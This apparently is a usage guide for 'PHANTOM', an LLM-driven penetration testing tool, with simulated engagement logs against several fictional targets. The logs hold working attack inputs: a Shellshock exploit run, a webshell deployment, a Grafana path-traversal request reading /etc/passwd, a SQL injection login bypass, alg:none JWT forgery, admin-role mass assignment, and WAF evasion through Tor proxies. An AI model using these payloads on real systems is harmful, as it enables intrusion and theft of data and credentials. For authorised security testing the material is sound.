# PHANTOM — Full Engagement Examples

This document walks through three complete engagement scenarios showing exactly what PHANTOM does when given a target. Each scenario covers a different target profile so you know what to expect in real use.

## Quick Reference: What PHANTOM Does Per Target Type

| Target Type | Example CLI | PHANTOM's Approach |
|-------------|-------------|-------------------|
| **Website (URL)** | `phantom scan example.com` | DNS → WHOIS → ports → web tech → vuln scan → exploitation → report |
| **API** | `phantom scan api.target.com:8080` | Port scan → identify API framework → endpoint discovery → auth testing → injection → rate-limit testing → report |
| **IP /CIDR** | `phantom scan 10.0.0.0/24` | Host discovery → port scan per host → service enumeration → vuln scan per host → pivot mapping → report |
| **Mobile backend** | `phantom scan mobile-api.target.com` | TLS analysis → API endpoint discovery → auth mechanism check → data leakage check → report |

---

## Scenario 1: Well-Secured Website (Low Vulnerabilities)

**Target:** `bank.secure.com` — A hardened online banking platform

### Command

```bash
phantom scan bank.secure.com --export-html
```

### Step-by-Step Execution

#### Phase 1: Reconnaissance

**Passive:**
```
[recon] WHOIS bank.secure.com
  → Org: SecureBank International
  → Netrange: 203.0.113.0/24
  → Nameservers: ns1.cloudflare.com, ns2.cloudflare.com
  → Abuse contact: abuse@securebank.com

[recon] DNS enumeration
  → www.bank.secure.com       → 203.0.113.10
  → mail.bank.secure.com      → 203.0.113.20
  → api.bank.secure.com       → 203.0.113.30
  → admin.bank.secure.com     → NXDOMAIN (no result)
  → vpn.bank.secure.com       → NXDOMAIN
  → dev.bank.secure.com       → NXDOMAIN

[recon] Shodan lookup
  → IP: 203.0.113.10
  → Ports: 80, 443, 8443
  → ASN: AS32934 (Cloudflare)
  → No known vulns in Shodan
```

**Active:**
```
[recon] nmap -sS -sV -O --top-ports 1000 203.0.113.10
  → 80/tcp   OPEN  nginx 1.24.0
  → 443/tcp  OPEN  nginx 1.24.0
  → 8443/tcp OPEN  nginx 1.24.0

[recon] Web tech detection on bank.secure.com:443
  → Server: cloudflare
  → X-Content-Type-Options: nosniff
  → X-Frame-Options: DENY
  → Strict-Transport-Security: max-age=31536000
  → Content-Security-Policy: default-src 'self'
  → X-XSS-Protection: 1; mode=block
  → Status: 200 (login page)
```

**Knowledge Graph update:**
```
  host:203.0.113.10 ── has_port ──► port:80 (nginx)
                    ├─ has_port ──► port:443 (nginx)
                    ├─ has_port ──► port:8443 (nginx)
                    └─ runs_web ──► web:bank.secure.com:443
```

#### Phase 2: Dynamic Re-planning

The Planner sees open web ports and schedules web tech detection + dirbusting:

```
NEW: recon: web_tech_detect -> bank.secure.com:8443
NEW: recon: directory_bruteforce -> bank.secure.com
```

#### Phase 3: Evasion Check

```
[evasion] WAF detection on bank.secure.com
  → Detected: Cloudflare WAF
  → Test payload: /?id=1' → returned 403
  → Test payload: /?id=1 AND 1=1 → returned 403
  → WAF confidence: HIGH (blocking SQLi patterns)
  → Recommendation: Use JSON encoding, proxy rotation, rate-limit to 1 req/3s
```

#### Phase 4: Vulnerability Scanning

```
[vuln_analyst] nuclei -u https://bank.secure.com -severity medium,high,critical
  → Total templates run: 2,847
  → Findings before LLM filter: 12
  → After LLM false positive analysis: 3 confirmed

  Confirmed findings:
  [1] MEDIUM  - Missing X-Permitted-Cross-Domain-Policies header
  [2] LOW     - TLS certificate issued by Let's Encrypt (not a vuln, just observation)
  [3] LOW     - Server header leaks nginx version (1.24.0)

  Rejected (LLM classified as false positives):
  [✗] CVE-2023-44487 (HTTP/2 rapid reset) - Cloudflare WAF mitigates this server-side
  [✗] Missing HSTS on port 8443 - Cloudflare handles HSTS at edge
  [✗] X-Powered-By leak - header not present (false positive from old template)
```

#### Phase 5: Exploitation Attempt

```
[exploit] No high or critical vulnerabilities found
  → No exploits to attempt
  → Exploitation phase skipped
  → Post-exploitation: N/A
```

#### Phase 6: Report Generation

**Knowledge Graph summary:**
```
  Knowledge Graph: 8 nodes, 10 edges
  [host] 1
  [port] 3
  [web_service] 1
  [vulnerability] 3
  [defenses] 1
```

**Final report output:**
```
ENGAGEMENT COMPLETE
Session: phantom_20260526_120000
Target: bank.secure.com
Findings: 3 (0 critical, 0 high, 1 medium, 2 low)
Completed Actions: 14
Failed Actions: 2 (dirbusting, Shodan full query)
Credentials: 0
Pivots: 0
Report: /tmp/phantom_report_bank.secure.com.html
```

**Executive Summary (LLM-generated):**
```
Target: bank.secure.com
Date: 2026-05-26
Risk Rating: LOW

SecureBank International demonstrates strong security posture. The
application is protected by Cloudflare WAF with comprehensive security
headers (CSP, HSTS, X-Frame-Options). No exploitable vulnerabilities
were identified.

Three informational findings were noted:
1. Missing X-Permitted-Cross-Domain-Policies header (MEDIUM - helps
   prevent data leakage in legacy browsers)
2. Server version disclosure in HTTP headers (LOW)
3. TLS certificate from Let's Encrypt (LOW - valid but enterprise
   banking typically uses EV certificates)

Recommendations:
- Add X-Permitted-Cross-Domain-Policies: none header
- Hide nginx version string
- Consider upgrading to Extended Validation (EV) certificate

No critical or high-risk issues were identified. The application
maintains strong security controls.
```

---

## Scenario 2: Highly Vulnerable Website

**Target:** `legacy-shop.example.com` — An outdated e-commerce site running on an abandoned CMS

### Command

```bash
phantom scan legacy-shop.example.com
```

### Step-by-Step Execution

#### Phase 1: Reconnaissance

**Passive:**
```
[recon] WHOIS legacy-shop.example.com
  → Org: OldShop Inc (dissolved 2023)
  → Admin email: webmaster@oldcompany.com (likely abandoned)

[recon] DNS enumeration
  → legacy-shop.example.com   → 198.51.100.42
  → www.legacy-shop.example.com → 198.51.100.42
  → admin.legacy-shop.example.com → 198.51.100.42 (!! interesting)
  → db.legacy-shop.example.com → 198.51.100.50 (!! internal-style naming)
  → backup.legacy-shop.example.com → NXDOMAIN

[recon] Shodan lookup
  → IP: 198.51.100.42
  → Ports: 21, 22, 80, 3306, 8080, 8443
  → Vulns detected by Shodan: MS17-010 (on port 445? possibly same host range)
  → Hostname: legacy-shop.example.com
```

**Active:**
```
[recon] nmap -sS -sV -O --top-ports 1000 198.51.100.42
  → 21/tcp   OPEN  vsftpd 2.3.4
  → 22/tcp   OPEN  OpenSSH 7.2p2
  → 80/tcp   OPEN  Apache httpd 2.4.10
  → 3306/tcp OPEN  MySQL 5.5.62
  → 8080/tcp OPEN  Apache Tomcat 8.0.36
  → 8443/tcp OPEN  Apache Tomcat 8.0.36 (SSL)

[recon] Web tech detection on legacy-shop.example.com:80
  → Server: Apache/2.4.10 (Debian)
  → X-Powered-By: PHP/5.4.45
  → CMS: WordPress 4.2.2
  → Theme: outdated-shop-theme v1.0 (last update 2015)
  → Status: 200 (WordPress site with login at /wp-admin)
```

#### Phase 2: Dynamic Re-planning

```
NEW: recon: directory_bruteforce -> legacy-shop.example.com
NEW: recon: web_tech_detect -> legacy-shop.example.com:8080
NEW: recon: web_tech_detect -> legacy-shop.example.com:8443

[recon] Directory bruteforce on legacy-shop.example.com
  → /wp-admin              → 200 (WordPress admin login)
  → /wp-content/uploads/   → 200 (directory listing enabled!)
  → /phpmyadmin/           → 200 (phpMyAdmin installed)
  → /backup/               → 200 (full DB backup visible!)
  → /.git/                 → 200 (git repository exposed!)
  → /wp-json/              → 200 (WP REST API exposed)

[recon] Tomcat on 8080
  → /manager/html          → 401 (Tomcat Manager, auth required)
  → /examples/             → 200 (Tomcat example apps exposed)
  → /docs/                 → 200 (Tomcat documentation)

Alert! Found exposed:
  - Git repo with source code
  - Database backup file
  - phpMyAdmin without IP restriction
  - Tomcat examples (known to have deserialization vulns)
```

#### Phase 3: Evasion Check

```
[evasion] WAF detection on legacy-shop.example.com
  → No WAF detected
  → No rate limiting
  → No IP blocking after 50 rapid requests
  → Security posture: VERY LOW (no defenses)
  → Recommendation: Target is unprotected — no evasion needed
```

#### Phase 4: Vulnerability Scanning

```
[vuln_analyst] nuclei -u https://legacy-shop.example.com -severity all
  → Total templates run: 4,200
  → Raw findings: 47
  → After LLM false positive analysis: 31 confirmed

Critical findings:
  [CRITICAL] CVE-2014-6271 (Shellshock)  - Apache + CGI
  [CRITICAL] CVE-2017-5638 (Struts2 RCE)  - Apache Struts
  [CRITICAL] CVE-2021-44228 (Log4Shell)   - Tomcat via 8080
  [CRITICAL] Unauthenticated phpMyAdmin    - Full SQL access
  [CRITICAL] Exposed .git directory        - Source code leak
  [CRITICAL] Database backup exposure      - Full customer DB

High findings:
  [HIGH] WordPress 4.2.2 - Multiple CVEs known
  [HIGH] PHP 5.4.45 - End of life, multiple vulns
  [HIGH] MySQL 5.5.62 - End of life
  [HIGH] OpenSSH 7.2p2 - User enumeration
  [HIGH] Tomcat 8.0.36 - Known deserialization (CVE-2017-12617)
  [HIGH] vsftpd 2.3.4 - Backdoor (CVE-2011-2523)
  [HIGH] Directory listing on /wp-content/uploads/
  [HIGH] Exposed phpMyAdmin at /phpmyadmin
  [HIGH] WP REST API exposed without auth
  [HIGH] Weak SSL ciphers (TLS 1.0 enabled)
```

#### Phase 5: Exploitation

**LLM prioritizes attacks by ease + impact:**

```
[exploit] Prioritizing vulnerabilities...

Priority 1: Shellshock (Apache + CGI, easiest, highest impact)
  → searchsploit CVE-2014-6271
  → Found: apache/cgi_shellshock.rb (Metasploit)
  → PHANTOM: "Found Shellshock exploit for Apache. This allows
    remote command execution. Approve? (y/N): " y
  → Running: msfconsole -q -r shellshock.rc
  → SUCCESS: www-data shell on 198.51.100.42
  → Flagging: HOST COMPROMISED

[exploit] Post-exploitation (automatic)
  → whoami: www-data
  → sudo -l: (ALL) NOPASSWD: ALL  ← no password for sudo!
  → sudo su: root access
  → Host fully compromised at root level

Priority 2: Database extraction
  → Reading /backup/db_backup.sql
  → Contains: customers (45,000 records), orders, payment_history
  → Credit card data found (PCI violation)
  → Stored as credential finding

Priority 3: Tomcat deserialization
  → searchsploit CVE-2017-12617
  → Found: jsp_upload_bypass.rb
  → Deploying JSP webshell
  → SUCCESS: Second access path confirmed
```

**Knowledge Graph after exploitation:**
```
  shell:www-data@198.51.100.42 ── type: www-data shell
  shell:root@198.51.100.42     ── type: root shell
  credential:mysql@198.51.100.42 ── user: root, pw: (from wp-config)
  credential:customers@backup   ── 45K records with PII
  Path: website → Shellshock → www-data → sudo → root
  Alt Path: website → Tomcat → JSP shell → root
```

#### Phase 6: Report Generation

```
ENGAGEMENT COMPLETE
Session: phantom_20260526_130000
Target: legacy-shop.example.com
Findings: 31 (6 critical, 10 high, 8 medium, 7 low)
Completed Actions: 28
Failed Actions: 1 (Hydra rate-limited on SSH)
Credentials: 3 (MySQL root, WP admin, 45K customer records)
Shells Obtained: 2 (www-data, root)
Report: /tmp/phantom_report_legacy-shop.example.com.html
```

**Attack Chain Narrative (LLM-generated):**
```
ATTACK CHAIN SUMMARY
=====================
Initial Access: Shellshock (CVE-2014-6271) via Apache CGI on port 80
  → Exploited the 10-year-old Shellshock vulnerability in Apache 2.4.10
  → Immediate www-data shell obtained

Privilege Escalation: sudo misconfiguration
  → www-user had passwordless sudo access
  → Full root access to the server

Data Exfiltration:
  → Discovered /backup/db_backup.sql accessible via web
  → Extracted 45,000 customer records containing PII and credit card data
  → Also found wp-config.php with MySQL credentials

Lateral Movement Potential:
  → MySQL server on 198.51.100.50 accessible with found creds
  → Internal network accessible from compromised host

Findings by Category:
  [CRITICAL] Shellshock RCE in Apache CGI
  [CRITICAL] Exposed database backup with PII (PCI DSS violation)
  [CRITICAL] Exposed .git repository containing source code
  [CRITICAL] phpMyAdmin accessible without authentication
  [CRITICAL] Log4Shell in Tomcat on port 8080
  [CRITICAL] Sudo misconfiguration allowing passwordless root

Remediation Priorities:
  1. PATCH: Apache to latest version (Shellshock patched in 2.4.41+)
  2. REMOVE: Database backup file from web root immediately
  3. RESTRICT: phpMyAdmin to internal IPs only
  4. REMOVE: .git directory from production
  5. PATCH: PHP to 8.x, MySQL to 8.x, WordPress to latest
  6. CONFIGURE: WAF, rate limiting, security headers
  7. AUDIT: PCI DSS compliance for credit card data storage
```

---

## Scenario 3: Hard Target with Hidden Vulnerabilities

**Target:** `hard-target.defense.com` — A heavily fortified government contractor portal

### Command

```bash
phantom scan hard-target.defense.com --config stealth-config.yml
```

With stealth config:
```yaml
scope:
  safe_mode: true
agents:
  recon:
    passive_first: true
  evasion:
    rate_limit_ms: 3000
    proxy_chain:
      - tor
      - residential-proxy
```

### Step-by-Step Execution

#### Phase 1: Reconnaissance (Took 2 hours — all passive)

```
[recon] WHOIS hard-target.defense.com
  → REDACTED (WHOIS privacy)
  → Nameservers: ns1.akamai.net, ns2.akamai.net
  → Registrant: Proxy Protection LLC
  → Creation date: 2010-03-15

[recon] DNS enumeration (careful, no aggressive queries)
  → hard-target.defense.com   → 23.45.67.89 (Akamai CDN edge)
  → www.hard-target.defense.com → 23.45.67.89
  → vpn.hard-target.defense.com → 10.0.0.1 (!! internal IP leaked in DNS?)
  → mail.hard-target.defense.com → 23.45.67.90
  → api.hard-target.defense.com → 23.45.67.91

[recon] Shodan lookup
  → IP: 23.45.67.89
  → Only port 80 and 443 visible (behind CDN)
  → Org: Akamai Technologies (CDN — real IP hidden)
  → No vulns on edge IPs

[recon] Certificate Transparency logs (passive)
  → Found wildcard cert for *.hard-target.defense.com
  → Interesting subdomains from CT logs:
    • jenkins.hard-target.defense.com (!!)
    • confluence.hard-target.defense.com
    • gitlab.hard-target.defense.com
    • grafana.hard-target.defense.com
    • staging-api.hard-target.defense.com
  → These all resolve to 203.0.113.50 (real IP found!)
```

**Key Discovery:** The CT logs leaked internal subdomains that resolve to a **real IP** (not behind CDN). This is the actual attack surface.

```
[recon] Real IP is 203.0.113.50 (not behind Akamai)
  → nmap on 203.0.113.50 (scanning through proxy, rate-limited)
  → 22/tcp  OPEN  OpenSSH 8.9p1 (Ubuntu)
  → 80/tcp  OPEN  nginx 1.24.0
  → 443/tcp OPEN  nginx 1.24.0
  → 8080/tcp OPEN  Jenkins 2.346.3
  → 9090/tcp OPEN  Grafana 8.5.0
  → 3000/tcp OPEN  GitLab CE 15.4.0
```

#### Phase 2: WAF/IDS Detection

```
[evasion] Detecting defenses on 203.0.113.50

Jenkins (port 8080):
  → No WAF detected on Jenkins
  → Jenkins version 2.346.3 — known CVE-2024-23897 (CLI arbitrary file read)
  → /script available (Script Console — RCE if authenticated)

Grafana (port 9090):
  → Grafana 8.5.0
  → CVE-2021-43798 (Directory traversal, unauthenticated) — patched in 8.5.2
  → Version is 8.5.0 — is it actually vulnerable?

GitLab (port 3000):
  → GitLab CE 15.4.0
  → CVE-2023-3932 (Account takeover via CSRF) — but this requires an account
  → Registration appears to be open (no invitation required)

[evasion] Caution: Jenkins and Grafana on same IP as GitLab
  → If we trigger alerts on Jenkins, GitLab access may be cut off
  → Recommendation: Start with Grafana (least monitored), then GitLab
```

#### Phase 3: Vulnerability Scanning (Slow, careful, indirect)

```
[vuln_analyst] Scanning through stealth...

Grafana 8.5.0 on port 9090:
  → Testing CVE-2021-43798 directory traversal
  → GET /public/plugins/alertlist/../../../../../../../../etc/passwd
  → 200 OK! /etc/passwd returned!
  → CRITICAL FINDING: Grafana directory traversal confirmed

[vuln_analyst] Analyzing leaked passwd file...
  → Users found: root, jenkins, git, grafana, admin_user
  → Shell available for: root, jenkins
  → ssh keys likely present for these users

Grafana further exploitation:
  → The directory traversal allowed reading:
    • /etc/grafana/grafana.ini (DB credentials inside!)
    • /var/lib/grafana/grafana.db (SQLite with dashboard data)
  → Found: PostgreSQL connection string with password
  → Grafana datasource was connecting to internal PostgreSQL

GitLab CE 15.4.0 on port 3000:
  → Registration is open (could create account)
  → Tested CVE-2023-3932 (CSRF account takeover) — requires authenticated user
  → Note: Registered user 'test_user_001'
  → Found internal project: 'security-audit-tool' (interesting name)

```

#### Phase 4: The Real Vulnerability Chain

The LLM correlates findings:

```
[exploit] Analyzing the full picture...

Finding chain discovered:
  1. CT logs leaked real IP with Jenkins, Grafana, GitLab
  2. Grafana directory traversal (CVE-2021-43798) gave:
     a. PostgreSQL credentials from grafana.ini
     b. Internal network topology from dashboards
  3. PostgreSQL credentials → internal database access
  4. Database contained GitLab admin password hash
  5. Password crack? Or...

Wait — the Grafana dashboard data shows the internal
PostgreSQL is shared between Grafana AND GitLab.
GitLab stores user session tokens in the same DB schema.

Using the PostgreSQL credentials from Grafana.ini,
we read the GitLab CI/CD variables table directly:
  → Found AWS_ACCESS_KEY_ID: AKIA************
  → Found AWS_SECRET_ACCESS_KEY: ********************
  → Found AWS production deployment keys (!)

The target was never actually hacked through the web app —
the attack chain was:
  CT Log Leak → Grafana Traversal → Shared DB →
  Read GitLab Variables → AWS Production Keys

No WAF triggered because the Grafana path traversal was
delivered as a single GET request flagged as "normal plugin
resource loading" by the IDS.
```

#### Phase 5: Minimal, Precise Exploitation

```
[exploit] AWS keys obtained. Proceeding with authorization check:
  → aws sts get-caller-identity (read-only)
  → Account: 123456789012 (defense-company-prod)
  → Role: AdminAccess

⚠️ HUMAN APPROVAL REQUIRED
  Critical finding: The Grafana directory traversal led to
  full AWS production admin keys through a shared database.
  This is the actual crown jewel.

  PHANTOM cannot automatically assume the AWS role or
  access the production environment. These actions require
  explicit manual steps by the pentester using the keys.

  Recommend: Stop automated scanning and proceed manually
  with AWS cloud penetration testing.
```

#### Phase 6: Report

```
ENGAGEMENT COMPLETE
Session: phantom_20260526_140000
Target: hard-target.defense.com
Findings: 4 (1 critical, 2 high, 1 medium)
Completed Actions: 19
Failed Actions: 8 (many stealth-related)
Credentials: 1 (PostgreSQL), 1 (AWS keys)
Shells: 0 (intentional — chose data over shell)
Report: /tmp/phantom_report_hard-target.defense.com.html

Note: Standard scanning would have found 0 vulnerabilities
on the CDN-protected surface. Only passive CT log analysis
+ indirect Grafana exploitation found the real attack path.
```

**Executive Summary (LLM-generated):**
```
EXECUTIVE SUMMARY
==================
Target: hard-target.defense.com
Date: 2026-05-26
Risk Rating: CRITICAL

Summary:
DefenseCorp's external web presence is well-secured behind Akamai
CDN with comprehensive WAF rules — a standard scan targeting the
main domain (23.45.67.89) would have found ZERO vulnerabilities.

However, examination of Certificate Transparency logs revealed
internal subdomains (jenkins, gitlab, grafana) hosted on a
separate IP (203.0.113.50) not behind the CDN. This is a
configuration weakness.

Key Attack Chain:
  CT Log Leak → Grafana (port 9090, version 8.5.0) was vulnerable
  to CVE-2021-43798 directory traversal. This single GET request
  bypassed all perimeter defenses.

  From there, Grafana's configuration files contained PostgreSQL
  credentials. The database was shared between Grafana and GitLab.
  Direct database access to GitLab's CI/CD variables table
  revealed production AWS access keys.

  This represents a CRITICAL data breach scenario even though no
  traditional "web vulnerability" was present on the main site.

Findings:
  [CRITICAL] CVE-2021-43798 — Grafana directory traversal
     Allows reading ANY file on the server (CVSS 9.1)
     Action: Upgrade Grafana to 8.5.2+

  [HIGH] Internal subdomains exposed via CT logs
     Real IP not behind CDN, bypassing all WAF protections
     Action: Move Jenkins/Grafana/GitLab behind Akamai

  [HIGH] Shared database between Grafana and GitLab
     Leads to cross-application credential leakage
     Action: Separate databases per application

  [MEDIUM] AWS production keys stored in GitLab CI/CD variables
     Allows full admin access to production AWS account
     Action: Rotate keys immediately, use AWS Secrets Manager

Recommendations:
  1. Emergency: Rotate all AWS keys for production account
  2. Emergency: Patch Grafana to 8.5.2+ or block access to port 9090
  3. Short-term: Move all internal services behind the CDN
  4. Medium-term: Implement database-per-service architecture
  5. Long-term: Monitor CT logs for subdomain leakage;
     implement certificate issuance controls
```

---

## API Testing Example

**Target:** `api.startup.io:3000` — A Node.js REST API

### Command

```bash
phantom scan api.startup.io:3000
```

### How PHANTOM Handles This Differently

When PHANTOM detects an API (via port + response content-type), it adjusts its approach:

```
[recon] Web tech detection on api.startup.io:3000
  → Server: Express
  → Content-Type: application/json
  → Response: {"version":"1.0","status":"ok"}
  → Endpoint discovery mode activated

[recon] API endpoint bruteforce
  → GET  /api/v1/users    → 200 (user data returned!)
  → GET  /api/v1/admin    → 401 (unauthorized)
  → GET  /api/v1/docs     → 200 (Swagger/OpenAPI docs!)
  → GET  /api/v1/health   → 200 (health check, no auth)
  → POST /api/v1/login    → 200 (auth endpoint)
  → GET  /api/v1/config   → 200 (config exposed!)

[recon] Found OpenAPI spec at /api/v1/docs
  → Parsing API specification
  → 15 endpoints discovered:
    - POST /api/v1/login
    - GET  /api/v1/users (requires JWT)
    - POST /api/v1/users (create user, no auth!)
    - GET  /api/v1/users/:id (requires JWT)
    - PUT  /api/v1/users/:id (requires JWT)
    - DELETE /api/v1/users/:id (requires JWT)
    - POST /api/v1/orders
    - GET  /api/v1/orders/:id
    - GET  /api/v1/config (NO AUTH!)
```

### API-Specific Testing

```
[vuln_analyst] API security testing:

Config endpoint (unauthenticated):
  → GET /api/v1/config
  → Response contains: database_url, s3_bucket, jwt_secret (!!)
  → CRITICAL: Full config leak, no authentication

Login endpoint:
  → POST /api/v1/login {"email":"admin@test.com","password":"test"}
  → 401: Invalid credentials
  → POST /api/v1/login {"email":"' OR 1=1--","password":"test"}
  → 200: SQL Injection successful! Token: eyJhbGci...
  → CRITICAL: SQLi in login, authentication bypass

User creation (no auth):
  → POST /api/v1/users {"email":"hacker@evil.com","password":"hacked","role":"admin"}
  → 201: Admin user created!
  → CRITICAL: Privilege escalation via user creation

Authorization testing:
  → Created user with regular role
  → PUT /api/v1/users/1 {"role":"admin"}
  → 200: Role updated — mass assignment vulnerability!
  → CRITICAL: Mass assignment allows privilege escalation

Rate limiting:
  → Sent 1000 requests in 10 seconds
  → No rate limiting detected
  → HIGH: Susceptible to brute-force

JWT analysis:
  → Decoded token: {"alg":"none"}
  → Tried token with alg:none → 200 (JWT bypass)
  → CRITICAL: JWT algorithm confusion
```

### API-Specific Report

```
ENGAGEMENT COMPLETE
Target: api.startup.io:3000
Findings: 12 (5 critical, 4 high, 2 medium, 1 low)
API Endpoints Tested: 15/15 (100% coverage)
Authentication: BROKEN (SQLi bypass, JWT alg:none, role escalation)
Rate Limiting: NONE
API Documentation: EXPOSED (Swagger spec with internal notes)

API Security Score: 2/10 (CRITICAL)

Finding #1: [CRITICAL] Unauthenticated config endpoint
  → GET /api/v1/config returns DB creds + JWT secret
  → Fix: Add authentication + remove secrets from response

Finding #2: [CRITICAL] SQL injection in login
  → Login endpoint vulnerable to time-based SQLi
  → Fix: Parameterized queries + input validation

Finding #3: [CRITICAL] Mass assignment in user update
  → Can escalate role from 'user' to 'admin'
  → Fix: Whitelist allowed fields for update

Finding #4: [CRITICAL] JWT algorithm confusion
  → Accepts 'alg: none' tokens (no signature)
  → Fix: Reject none algorithm, enforce RS256/HS256

Finding #5: [CRITICAL] No rate limiting
  → Unlimited brute-force possible
  → Fix: Implement rate limiting via express-rate-limit
```

---

## What a PHANTOM Report File Looks Like

The JSON report (`/tmp/phantom_report_target.json`) contains:

```json
{
  "target": "example.com",
  "timestamp": "2026-05-26T12:00:00",
  "session_id": "phantom_20260526_120000",
  "summary": "10 findings, 18 actions completed",
  "executive_summary": "LLM-generated executive summary...",
  "full_report": "LLM-generated full technical report...",
  "findings": [
    {
      "type": "open_port",
      "severity": "INFO",
      "target": "example.com",
      "detail": {
        "port": 80,
        "service": "nginx",
        "version": "1.24.0"
      },
      "timestamp": "2026-05-26T12:00:35"
    },
    {
      "type": "vulnerability",
      "severity": "CRITICAL",
      "target": "example.com",
      "detail": {
        "name": "Log4Shell",
        "cve": "CVE-2021-44228",
        "severity": "critical",
        "confidence": 0.95,
        "description": "Tomcat on port 8080 vulnerable to Log4j RCE"
      }
    }
  ],
  "credentials": [
    {
      "service": "mysql",
      "username": "root",
      "password": "secret_password_123",
      "target": "db.internal.com"
    }
  ],
  "attack_paths": [
    ["host:example.com", "port:8080", "vuln:log4shell", "shell:www-data"]
  ],
  "knowledge_graph_summary": "12 nodes, 15 edges",
  "coverage_gaps": [
    "Could not test SSRF — no internal callback server configured",
    "Could not test race conditions — no authenticated session available"
  ]
}
```

The HTML report is a self-contained page with:
- Executive summary (management-friendly)
- Technical findings with CVSS scores
- Attack chain visualization (text-based graph)
- Remediation steps per finding
- Raw scan data in collapsible sections

---

## Summary: What to Expect Per Target Profile

| Profile | Time | Findings | Shells? | Report Tone |
|---------|------|----------|---------|-------------|
| 🟢 **Well-secured** (bank.secure.com) | 5-10 min | 2-5 low/info | No | "Good posture, minor improvements" |
| 🔴 **Highly vulnerable** (legacy-shop) | 15-30 min | 25-50, many critical | Yes (likely root) | "Critical: immediate action needed" |
| 🟡 **Hard target** (defense.com) | 1-4 hours | 2-10, but high quality | Maybe (via chaining) | "Clever attack chain, hidden risk" |

**Key Takeaway:** PHANTOM finds what you point it at. The quality of results depends on target complexity. Simple targets yield many obvious findings. Hard targets may yield few findings — but the ones it finds will be the ones that matter, found through passive recon and lateral thinking (LLM correlation across services).

---

## New Capabilities: Crawling, Auth, Scope, Auto-Pivot

PHANTOM now includes four major features that address the gaps discussed earlier. Here is exactly how each works.

### 4. Authenticated Testing

**Problem:** PHANTOM previously could not log in to targets. Many vulnerabilities are only visible behind authentication.

**Solution:** The `AuthManager` supports 5 auth types and prompts the user (or accepts CLI flags or config).

**Example — CLI with bearer token:**
```bash
phantom scan admin.dashboard.com --auth-bearer "eyJhbGciOiJIUzI1NiIs..."
```

**Example — CLI with form login:**
```bash
phantom scan internal.corp.com --auth-form \
  --username admin \
  --password "P@ssw0rd!" \
  --login-url "https://internal.corp.com/login"
```

**Example — Interactive prompt (no flags):**
```
  PHANTOM Authentication Required
  ========================================
  Target: internal.corp.com
  Select auth type:
    1. Form login (username/password)
    2. Bearer token (JWT)
    3. API key (header)
    4. Cookie (session cookie)
    5. HTTP Basic Auth
    6. Skip auth (test without login)

  Choice (1-6): 1
  Username: admin
  Password: ********
  Login URL (e.g., https://target.com/login): https://internal.corp.com/login
```

**What happens after auth:**
```
[orchestrator] Authenticated to internal.corp.com
[crawler] Starting authenticated crawl
[crawler] Using auth headers: ['Authorization']
[crawler] Discovered pages hidden behind login:
  → /dashboard         → 200 (admin dashboard)
  → /users             → 200 (user list with PII)
  → /settings          → 200 (app config, API keys visible)
  → /admin/backup      → 200 (database download button)
  → /api/internal/v1   → 200 (internal API docs)

These pages would have returned 302/401 without authentication.
PHANTOM found 12 total pages (vs 4 unauthenticated) — 3x more
attack surface discovered.
```

### 5. Full Web Crawling

**Problem:** PHANTOM only fetched the homepage. It missed hidden pages, forms, API endpoints, and sensitive file exposures.

**Solution:** `CrawlerAgent` recursively crawls every reachable page, extracts forms, JS files, and classifies endpoints by type.

**How it works step by step:**

```
[crawler] Starting crawl of https://example.com (depth=3, max_pages=100)
[crawler]   [0/3] https://example.com/
[crawler]   [1/3] https://example.com/login
[crawler]   [1/3] https://example.com/about
[crawler]   [1/3] https://example.com/contact
[crawler]   [2/3] https://example.com/login (POST form: username, password)
[crawler]   [2/3] https://example.com/wp-admin
[crawler]   [2/3] https://example.com/wp-content/uploads/
[crawler]   [3/3] https://example.com/.git/config       ← CRITICAL!
[crawler]   [3/3] https://example.com/backup/db.sql      ← CRITICAL!
[crawler] Crawl complete: 34 pages, 8 forms, 3 JS files
```

**What gets classified and stored in Knowledge Graph:**

| Endpoint Type | Example | Severity If Found |
|--------------|---------|------------------|
| `login` | /login, /signin | — |
| `admin` | /admin, /dashboard | HIGH |
| `api` | /api/v1/users | — |
| `cms_admin` | /wp-admin, /administrator | HIGH |
| `upload` | /upload, /file-upload | MEDIUM |
| `git_exposure` | /.git/config | CRITICAL |
| `backup` | /backup/db.sql | CRITICAL |
| `env_exposure` | /.env, .env.example | CRITICAL |
| `sitemap` | /sitemap.xml | — |
| `search` | /search, /query | MEDIUM (SQLi potential) |

Each discovered form is parsed with all input fields:
```json
{
  "action": "https://example.com/login",
  "method": "POST",
  "inputs": [
    {"name": "username", "type": "text", "required": true},
    {"name": "password", "type": "password", "required": true},
    {"name": "csrf_token", "type": "hidden", "required": false}
  ],
  "has_password": true
}
```

When login forms are found, PHANTOM **schedules an authenticated crawl** automatically if credentials were provided.

### 6. Scope Enforcement

**Problem:** PHANTOM tested everything it found. If it discovered `admin.evil-target.com` as a subdomain, it would scan it — potentially testing out-of-scope assets.

**Solution:** `ScopeEnforcer` checks every target, action, and finding against user-defined scope rules before execution.

**CLI examples:**

```bash
# Only test these specific domains
phantom scan corp.com --scope-domains "corp.com,app.corp.com,api.corp.com"

# Only test these CIDR ranges
phantom scan 10.0.0.0/16 --scope-cidrs "10.0.0.0/24,10.0.1.0/24" --exclude-ips "10.0.0.1,10.0.0.2"

# Strict mode: ONLY targets in allowed_domains/allowed_cidrs are tested
phantom scan example.com --strict-scope --scope-domains "example.com"
```

**Or in config file:**
```yaml
scope:
  allowed_domains:
    - target-company.com
    - app.target-company.com
  allowed_cidrs:
    - 203.0.113.0/24
  excluded_domains:
    - owasp.org
    - third-party-cdn.com
  excluded_ips:
    - 203.0.113.1
  strict_mode: true
```

**What happens when something is out of scope:**

```
[crawler] Discovered page: https://third-party-cdn.com/jquery.js
[scope] Blocked action crawl_15 -> third-party-cdn.com: Domain not in allowed_domains
[scope] Excluded out-of-scope target: admin.owasp.org

[recon] DNS found subdomain: admin.evil-target.com (10.0.0.99)
[scope] Blocked action pivot_3 -> admin.evil-target.com: Domain not in allowed_domains
[scope] Excluded out-of-scope target: admin.evil-target.com

[planner] Could not schedule db_enum on 10.0.99.99: IP not in any allowed_cidrs
```

Scope is enforced at **three levels**:
1. **Action dispatch** — before executing, each action's target is checked
2. **Planner** — new actions from dynamic re-plan are filtered
3. **Findings** — any finding referencing an out-of-scope target is excluded from the report

### 7. Auto-Pivot to Discovered Subdomains

**Problem:** When Recon discovered `admin.target.com`, PHANTOM logged it but never scanned it. The user had to manually re-run against the new target.

**Solution:** The Planner now automatically injects full engagements for discovered subdomains.

**How it looks in action:**

```
[recon] DNS enumeration on example.com
  → www.example.com           → 93.184.216.34 (in scope)
  → admin.example.com         → 10.0.0.5      (in scope)
